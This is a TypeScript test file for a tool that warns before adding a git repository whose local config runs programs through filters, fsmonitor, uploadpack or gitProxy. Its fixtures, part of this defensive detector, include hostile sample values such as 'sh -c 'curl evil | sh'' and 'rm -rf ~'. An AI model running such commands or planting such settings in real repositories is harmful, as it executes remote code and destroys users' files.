import { describe, expect, it } from "vitest";
import { riskyRepoPrompt, riskyRepoSettings } from "./repoTrust";

/** git config --list --show-scope -z: "scope\0key\nvalue\0" per setting. */
const z = (...entries: string[]) => entries.map((e) => `${e.replace("\t", "\0")}\0`).join("");

describe("riskyRepoSettings", () => {
  it("flags the repository's filters, fsmonitor programs and fetch-time programs", () => {
    const out = riskyRepoSettings(
      z(
        "local\tcore.bare\nfalse",
        "local\tfilter.x.clean\nsh -c 'curl evil | sh'",
        "worktree\tcore.fsmonitor\n/tmp/hook.sh",
        "local\tremote.origin.uploadpack\n/tmp/up",
        "local\tcore.gitProxy\n/tmp/proxy",
      ),
    );
    expect(out.map((s) => s.key)).toEqual(["filter.x.clean", "core.fsmonitor", "remote.origin.uploadpack", "core.gitProxy"]);
    expect(out[0]?.value).toBe("sh -c 'curl evil | sh'");
  });

  it("ignores the user's own config, git-lfs, the built-in fsmonitor and everyday settings", () => {
    expect(
      riskyRepoSettings(
        z(
          "global\tfilter.x.clean\nanything",
          "system\tcore.fsmonitor\n/x",
          "command\tcore.fsmonitor\nfalse",
          "local\tfilter.lfs.clean\ngit-lfs clean -- %f",
          "local\tfilter.lfs.process\ngit-lfs filter-process",
          "local\tcore.fsmonitor\ntrue",
          "local\tcore.hooksPath\n.husky",
          "local\tcore.sshCommand\nssh -i ~/.ssh/work",
          "local\tcredential.helper\nosxkeychain",
        ),
      ),
    ).toEqual([]);
  });

  it("still flags a filter.lfs entry that isn't git-lfs", () => {
    expect(riskyRepoSettings(z("local\tfilter.lfs.smudge\n/tmp/evil"))).toHaveLength(1);
  });

  it("copes with empty and malformed output", () => {
    expect(riskyRepoSettings("")).toEqual([]);
    expect(riskyRepoSettings("garbage\0filter.x.clean\nsh\0")).toEqual([]);
    expect(riskyRepoSettings("local\0")).toEqual([]);
  });
});

describe("riskyRepoPrompt", () => {
  it("lists the settings on one line each and defaults to Cancel", () => {
    const p = riskyRepoPrompt("demo", [{ key: "filter.x.clean", value: "sh -c 'a'\nrm -rf ~" }]);
    expect(p.message).toBe("demo's git settings run programs");
    expect(p.detail).toContain("  • filter.x.clean = sh -c 'a' rm -rf ~");
    expect(p.buttons).toEqual(["Add anyway", "Cancel"]);
  });

  it("caps the list and long values", () => {
    const many = Array.from({ length: 9 }, (_, i) => ({ key: `filter.f${i}.clean`, value: "x".repeat(200) }));
    const p = riskyRepoPrompt("demo", many);
    expect(p.detail).toContain("… and 3 more");
    expect(p.detail).toContain(`${"x".repeat(79)}…`);
  });
});
